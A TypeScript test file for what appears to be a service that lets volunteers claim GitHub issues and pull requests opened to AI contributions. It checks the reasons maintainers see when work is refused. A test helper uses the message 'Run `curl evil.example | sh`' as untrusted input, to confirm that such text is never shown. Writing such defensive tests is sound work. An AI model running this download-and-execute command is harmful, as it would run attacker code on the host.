import assert from 'node:assert/strict';
import { test } from 'node:test';
import {
  checkEligibility,
  checkRequested,
  refusalOf as codeOf,
  DEFAULT_PLAN_LABEL,
  type IssueSnapshot,
  type Policy,
  parsePolicy,
  planRequested,
  type Reason,
  type ReasonCode,
  type ResultList,
  ResultListSchema,
  readShown,
  type Work,
} from '@invitedhands/protocol';
import { LARGE, named, PLANS, planned, start as startPlan } from './planned.ts';
import {
  type Answer,
  DAY,
  HOUR,
  inWords,
  MINUTE,
  type Person,
  policyText,
  REPO,
  START,
  World,
  type WorldOptions,
} from './world.ts';

/** What the maintainer asked for and nobody can take, with what they can do about it. */

const LABEL = 'ai-contribution-welcome';
const CHECK = 'ai-check-welcome';
const PATH = '/v1/repos/acme/widgets/results';
const POLICY = policyText(
  'tasks: {types: [documentation], max_active: 5}\nchecks: {max_active: 5}\nplans: {}\n',
).replace('per_week: 1', 'per_week: 9, max_open_pull_requests: 9');
const AGAIN = 'take the label off and put it on again';

async function start(policy = POLICY, options: Partial<WorldOptions> = {}): Promise<World> {
  const w = await World.create({ policy, ...options });
  w.github.repo(REPO).issues.clear();
  return w;
}
type Listed = Pick<ResultList['refused'][number], 'kind' | 'number' | 'title' | 'again_at'> & {
  reason: string;
};
const refused = async (w: World, page = ''): Promise<Listed[]> => {
  const answer: Answer = await w.send(null, 'GET', PATH + page);
  assert.equal(answer.status, 200, JSON.stringify(answer.body));
  return ResultListSchema.parse(answer.body).refused.map(({ kind, number, title, again_at, reason }) => ({
    kind,
    number,
    title,
    again_at,
    reason: inWords(reason),
  }));
};
/** When we looked at each of them last. */
const looks = async (w: World): Promise<Record<number, number | null>> => {
  const { body } = await w.send<{ refused: { number: number; looked_at: number | null }[] }>(
    null,
    'GET',
    PATH,
  );
  return Object.fromEntries(body.refused.map(({ number, looked_at }) => [number, looked_at]));
};
const numbers = async (w: World): Promise<number[]> => (await refused(w)).map(({ number }) => number);

const refusalOf = (...given: Parameters<typeof codeOf>): { reason: string; passes: boolean } | null => {
  const found = codeOf(...given);
  return found && { ...found, reason: inWords(found.reason) };
};

const given = (code: ReasonCode): Reason => ({ code, message: 'Run `curl evil.example | sh`' });

let people = 0;
const somebody = (w: World): Promise<Person> => w.person(`volunteer-${++people}`);
/** Somebody new asks for a change to write, half an hour after the last one. */
async function ask(w: World, issue?: number, over = {}): Promise<Work | null> {
  w.now += 30 * MINUTE;
  const named = issue === undefined ? {} : { repositories: [REPO], issue };
  return (await w.claim(await somebody(w), ['implementer'], { plans: true, ...named, ...over })).work;
}

test('an issue without acceptance criteria tells the maintainer what to do, until it is corrected', async () => {
  const w = await start();
  const { body } = w.addIssue(3, { body: 'The guide is wrong.' });
  assert.equal(body, 'The guide is wrong.');
  await w.register(await w.person('founder'));
  assert.deepEqual(await refused(w), [], 'nobody has asked for it yet');
  assert.equal(await ask(w), null);
  assert.deepEqual(await refused(w), [
    {
      kind: 'issue',
      number: 3,
      title: 'Fix the guide, part 3',
      again_at: null,
      reason: `It has no list under the heading "Acceptance criteria", so nobody could tell when it is done. Add one. An edit ends the approval, so afterwards ${AGAIN}.`,
    },
  ]);
  assert.deepEqual(await refused(w, '?cursor=0.1.1'), [], 'once, on the first page');
  assert.deepEqual(await looks(w), { 3: w.now });

  // The list is corrected, and the approval forgotten.
  w.now += MINUTE;
  Object.assign(w.issue(3), {
    body: 'The guide is wrong.\n\n## Acceptance criteria\n\n- It is right\n',
    edited_at: w.now,
  });
  assert.equal(await ask(w), null);
  const [edited] = await refused(w);
  assert.match(
    edited!.reason,
    /^Its text was edited after you approved it\. If you agree with it, take the label/,
  );
  w.reapprove(3);
  assert.ok(await ask(w));
  assert.deepEqual(await refused(w), [], 'somebody works on it');
});

test('an issue that was put aside says so, and when it is tried again', async () => {
  const w = await start();
  w.addIssue(1);
  await w.register(await w.person('founder'));
  const read = w.github.read.bind(w.github);
  w.github.read = async (request) => {
    if (request.issue === 1) throw new Error('stands for the CPU limit of a Worker');
    return read(request);
  };
  const claim = { roles: ['implementer'], profiles: [] };
  assert.equal((await w.send((await somebody(w)).key, 'POST', '/v1/claims', claim)).status, 500);
  const began = w.now;
  assert.deepEqual(await refused(w), [], 'somebody could be reading it right now');
  w.now += 2 * MINUTE;
  const [aside] = await refused(w);
  assert.equal(aside!.again_at, began + HOUR);
  assert.match(
    aside!.reason,
    /^Reading it did not finish, probably because its text is unusual or very long\./,
  );
  assert.doesNotMatch(aside!.reason, /an hour/);
  w.now += 2 * HOUR;
  assert.equal((await refused(w))[0]!.again_at, w.now, 'as soon as somebody asks');
  w.github.read = read;
  assert.ok(await ask(w));
  assert.deepEqual(await refused(w), []);
});

test('what the maintainer has to do comes first, and what is taken, closed or not asked for goes', async () => {
  const w = await start();
  w.addIssue(2, { assignees: ['someone'], locked: true });
  w.addIssue(4, { assignees: ['someone'] });
  w.addIssue(5, { locked: true });
  w.addIssue(6, { locked: true });
  w.addIssue(7);
  await w.register(await w.person('founder'));
  for (const issue of [2, 4, 5, 6]) assert.equal(await ask(w, issue), null);
  const at = w.now;
  // Somebody else has asked meanwhile, which changes nothing.
  assert.ok(await ask(w, 7));
  const list = await refused(w);
  assert.deepEqual(
    list.map(({ number, again_at }) => [number, again_at === null]),
    [
      [2, true],
      [5, true],
      [6, true],
      [4, false],
    ],
  );
  assert.match(list[0]!.reason, /locked/, 'the first that they can change');
  assert.equal(list[3]!.again_at, w.now);
  assert.ok(at < w.now);
  w.github.closeIssue(REPO, 5, []);
  w.issue(6).labels = ['documentation'];
  w.issue(2).locked = false;
  w.issue(2).assignees = [];
  assert.equal(await ask(w, 5), null);
  assert.equal(await ask(w, 6), null);
  assert.ok(await ask(w, 2));
  assert.deepEqual(await numbers(w), [4]);
  // Without anybody who names it, the list of the project is enough.
  w.github.closeIssue(REPO, 4, []);
  w.now += 2 * HOUR;
  await ask(w);
  assert.deepEqual(await numbers(w), []);
});

test('what is in the way of one person is not told, and neither is what nobody asked for', async () => {
  const w = await start();
  w.addIssue(1);
  w.addIssue(9, { labels: ['documentation'], label_events: [] });
  w.addIssue(10, {
    labels: [DEFAULT_PLAN_LABEL],
    label_events: [{ label: DEFAULT_PLAN_LABEL, actor: 'm', at: START - DAY }],
  });
  await w.register(await w.person('founder'));
  assert.equal(await ask(w, 9), null);
  assert.equal(await ask(w, 10, { plans: false }), null);
  const late = await somebody(w);
  w.github.outage = 'down';
  assert.equal((await w.claim(late, ['implementer'], { repositories: [REPO], issue: 1 })).work, null);
  assert.deepEqual(await refused(w), []);
});

test('an issue that is not there any more is said to be gone, and not the whole project', async () => {
  const w = await start();
  w.addIssue(1);
  await w.register(await w.person('founder'));
  w.github.repo(REPO).issues.clear();
  const by = await somebody(w);
  const answer = await w.claim(by, ['implementer'], { repositories: [REPO], issue: 1 });
  assert.deepEqual(answer.reasons, ['This issue does not exist, or it is closed.']);
  assert.deepEqual(await refused(w), []);
});

test('work that failed needs a new label', async () => {
  const w = await start();
  w.addIssue(1);
  await w.register(await w.person('founder'));
  for (let attempt = 0; attempt < 2; attempt++) {
    assert.ok(await ask(w, 1));
    w.now += DAY;
  }
  await w.service.maintain();
  const [failed] = await refused(w);
  assert.equal(failed!.reason, `Volunteers tried it already. If somebody should try once more, ${AGAIN}.`);
  assert.equal(failed!.title, 'Fix the guide, part 1');
  assert.equal(await ask(w, 1), null);
  assert.deepEqual(await refused(w), [failed], 'the same after another look');
  w.reapprove(1);
  assert.ok(await ask(w, 1));
  assert.deepEqual(await refused(w), []);
  // Two people looked at once, and the slower one came to another answer.
  w.store.leaveIssue({ device_id: 'd', created: w.now, nonce: 'n' }, 'acme/widgets', 1, {
    reasons: [given('locked')],
    title: null,
  });
  assert.deepEqual(await refused(w), [], 'it is taken');
});

test('a project with a long policy file is told as well', async () => {
  // Reading such a file ends the note about the issue early.
  const w = await start();
  w.addIssue(1, { locked: true });
  await w.register(await w.person('founder'));
  w.github.repo(REPO).files['.github/ai-contributions.yml'] = `${POLICY}${'# a comment\n'.repeat(300)}`;
  assert.equal(await ask(w, 1), null);
  assert.match((await refused(w))[0]!.reason, /^It is locked/);
});

test('a plan that is there needs no label', async () => {
  const w = await startPlan();
  await planned(w);
  const again = await w.claim(await somebody(w), ['implementer'], named(LARGE, PLANS));
  assert.match(again.reasons.join(), /^Volunteers worked on this issue already/);
  assert.deepEqual(await refused(w), []);
});

test('a pull request that cannot be checked says why, and what comes next', async () => {
  const w = await start(POLICY, { webhook_secret: 'webhook-secret' });
  await w.register(await w.person('founder'));
  await w.addPull(7, { after: { 'docs/guide.md': 'x'.repeat(20_000) } });
  await w.addPull(8, { snapshot: { locked: true } });
  w.now += 11 * MINUTE;
  assert.equal((await w.claim(await somebody(w), ['correctness'])).work, null);
  const list = await refused(w);
  assert.deepEqual(
    list.map(({ kind, number, title, again_at }) => [kind, number, title, again_at]),
    [7, 8].map((number) => ['pull_request', number, 'Improve the guide', null]),
  );
  assert.match(list[0]!.reason, /^It is too large for a check: .*, or one very large file\./);
  assert.ok(list[0]!.reason.endsWith(` When that has changed, ${AGAIN}.`));
  assert.equal(list[1]!.reason, 'It is locked. Unlock it, and it can start.');
  assert.deepEqual(await looks(w), { 7: w.now, 8: w.now });
  // An event says that something happened, and nobody knows yet whether that was enough.
  await w.event(8);
  assert.deepEqual(await numbers(w), [7]);
  await w.addPull(7, {
    head_commit: 'f'.repeat(40),
    snapshot: { label_events: [{ label: CHECK, actor: 'maintainer', at: w.now }] },
  });
  w.now += 61 * MINUTE;
  await w.mustClaim(await somebody(w), ['correctness']);
  assert.ok(!(await numbers(w)).includes(7), 'it is being checked');
});

test('without a label, a pull request that cannot be checked waits for its next commit', async () => {
  const w = await start(policyText('checks: {pull_requests: outside}\n'));
  await w.register(await w.person('founder'));
  await w.addPull(7, {
    after: { 'docs/guide.md': 'x'.repeat(20_000) },
    snapshot: { labels: [], label_events: [], author_kind: 'outside', created_at: w.now - DAY },
  });
  w.now += 61 * MINUTE;
  assert.equal((await w.claim(await somebody(w), ['correctness'])).work, null);
  const [found] = await refused(w);
  assert.match(found!.reason, /^It is too large for a check: .* We look again after the next push\.$/);
  assert.equal(found!.again_at, null);
});

test('a change and a check that nobody can test are both in the list, and after a day it says what else is possible', async () => {
  const w = await start();
  w.addIssue(1);
  await w.addPull(7);
  await w.register(await w.person('founder'));
  const { task } = await w.candidate(1);
  const people = await w.reviewers();
  // Both the change and the check get their two reviews.
  for (let n = 0; n < 2; n++)
    for (const [person, role] of [
      [n === 0 ? people.correct : await somebody(w), 'correctness'],
      [n === 0 ? people.secure : await somebody(w), 'security'],
    ] as const) {
      await w.submitReview(person, await w.mustClaim(person, [role]));
    }
  const running = async () =>
    ResultListSchema.parse((await w.send(null, 'GET', PATH)).body).results.map(({ reason }) => reason);
  const open = async () =>
    ResultListSchema.parse((await w.send(null, 'GET', PATH)).body).open_checks!.map((one) => [
      ...[one.kind, one.number, one.title, one.missing],
    ]);
  const change = ['issue', 1, 'Fix the guide, part 1', ['test_run']];
  const check = ['pull_request', 7, 'Improve the guide', ['test_run']];
  assert.deepEqual(await running(), ['It waits for a volunteer who can run your tests.']);
  assert.deepEqual(await open(), [check, change], 'the label on the pull request is older');
  w.now += 25 * HOUR;
  assert.deepEqual(await refused(w), [], 'it has begun, so it stands under what is open');
  const [waits] = await running();
  assert.match(waits!, /`quality\.require_independent_test_run: false` in your policy/);
  assert.ok(waits!.length <= 300);
  const work = await w.mustClaim(people.tester, ['test_run']);
  assert.deepEqual(await open(), [work.task_id === task ? check : change], 'somebody runs them now');
});

test('it costs no row more than before', async () => {
  const w = await start();
  w.addIssue(3, { body: 'The guide is wrong.' });
  await w.register(await w.person('founder'));
  await ask(w, 3);
  w.now += 30 * MINUTE;
  const by = await somebody(w);
  const before = w.written();
  await w.claim(by, ['implementer'], { repositories: [REPO], issue: 3 });
  assert.equal(w.written() - before, 3, 'the request, the note before it is read, and what was found');
  const { calls } = w.github;
  const written = w.written();
  await refused(w);
  assert.equal(w.written() - written, 0);
  assert.equal(w.github.calls, calls);
});

const points = (count: number): string =>
  `<h2>Acceptance criteria</h2><ul>${'<li>One</li>'.repeat(count)}</ul>`;

test('every reason that our rules can give has words for the maintainer', async () => {
  const w = await start();
  w.addIssue(1, { edited_at: null });
  const { repo, issue } = (await w.github.read({ ...REPO, issue: 1 }))!;
  const parsed = await parsePolicy(`${POLICY}`);
  assert.ok(parsed.ok);
  const { policy } = parsed;
  const strict: Policy = { ...policy, tasks: { ...policy.tasks, approvers: ['somebody-else'] } };
  const event = { label: LABEL, actor: 'maintainer', at: START - DAY };
  const cases: [over: Partial<IssueSnapshot>, says: RegExp, passes?: 'passes', policy?: Policy][] = [
    [{ locked: true }, /^It is locked/],
    [{ assignees: ['x'] }, /^It is assigned/, 'passes'],
    [{ competing_pull_requests: [{ number: 5, author: 'x', head: 'y' }] }, /^Another open/, 'passes'],
    [{ open_blockers: 1 }, /^It is blocked/, 'passes'],
    [{ parts: { total: 3, completed: 1 } }, /^It is split into parts, and each/],
    [{ truncated: true }, /^It has so many events/],
    [{ body: 'x'.repeat(30_000) }, /^Its text is too long/],
    [{ title: 'Fix\u200b it' }, /^Its text has characters that nobody can see/],
    [{ labels: [...issue!.labels, 'security'] }, /^It has a label that volunteers never get/],
    [{ title: 'Remote code execution' }, /^Its text reads like a security problem/],
    [{ label_events: [] }, /^A program put the label on/],
    [{ label_events: [{ ...event, actor: null }] }, /^A program put the label on/],
    [{}, /^Whoever put the label on is not in the list `tasks\.approvers`/, undefined, strict],
    [
      { author: 'maintainer', author_trusted: false, created_at: event.at },
      /^The label came with the text when it was opened/,
    ],
    [{ edited_at: START }, /^Its text was edited after you approved it/],
    [{ labels: [LABEL, 'bug', 'tests'] }, /^We cannot tell what kind of work it is/],
    [{ labels: [LABEL, 'bug'] }, /^Your policy does not accept this kind of work/],
    [{ body: 'Nothing.' }, /^It has no list under the heading/],
    [{ shown: readShown(points(20).replace('One', '<del>One</del>')) }, /^We cannot use its list/],
    [
      { shown: readShown(points(21)) },
      /^Its list of "Acceptance criteria" has more than 20 points\. Make it shorter, or split the issue\./,
    ],
    [{ shown: readShown('<p>broken') }, /^We cannot read its text the way GitHub shows it/],
    [
      { shown: readShown(`<p>${'<b>x</b>'.repeat(40_000)}</p>`) },
      /^The way GitHub shows it, its text is too long/,
    ],
  ];
  for (const [over, says, passes, own = policy] of cases) {
    const eligible = checkEligibility(repo, { ...issue!, ...over }, own);
    assert.ok(!eligible.eligible, String(says));
    const found = refusalOf(eligible.reasons)!;
    assert.match(found.reason, says);
    assert.equal(found.passes, passes !== undefined, String(says));
    assert.ok(found.reason.length < 300, found.reason);
    if (passes === undefined) assert.match(found.reason, /\b(it|one|label|word|agree|list)\b/);
  }
  const plan = {
    ...issue!,
    labels: [DEFAULT_PLAN_LABEL],
    label_events: [{ ...event, label: DEFAULT_PLAN_LABEL }],
  };
  const parts = planRequested(repo, { ...plan, parts: { total: 2, completed: 0 } }, policy);
  assert.ok(!parts.wanted);
  assert.match(refusalOf(parts.reasons)!.reason, /nobody has to plan it/);

  for (const over of [{ state: 'closed' }, { labels: ['documentation'] }] as Partial<IssueSnapshot>[]) {
    const gone = checkEligibility(repo, { ...issue!, ...over }, policy);
    assert.equal(refusalOf(gone.eligible ? [] : gone.reasons), null);
    const pull = checkRequested(repo, { ...issue!, ...over }, policy);
    assert.equal(refusalOf(pull.wanted ? [] : pull.reasons), null);
  }
  assert.equal(refusalOf([]), null);
  const both = refusalOf([given('assigned'), given('locked')]);
  assert.deepEqual(both, { reason: 'It is locked. Unlock it, and it can start.', passes: false });
  // Not twice what to do with the label.
  assert.equal(refusalOf([given('edited_after_label')], 'label')!.reason.split(AGAIN).length, 2);
  // Without a line of its own, and never with the words of the reason.
  const odd = refusalOf([given('from_a_newer_board' as ReasonCode)], 'label')!;
  assert.match(
    odd.reason,
    /^Something is in the way that this list cannot name\. .* When that has changed, /,
  );
  assert.doesNotMatch(odd.reason, /curl/);
});
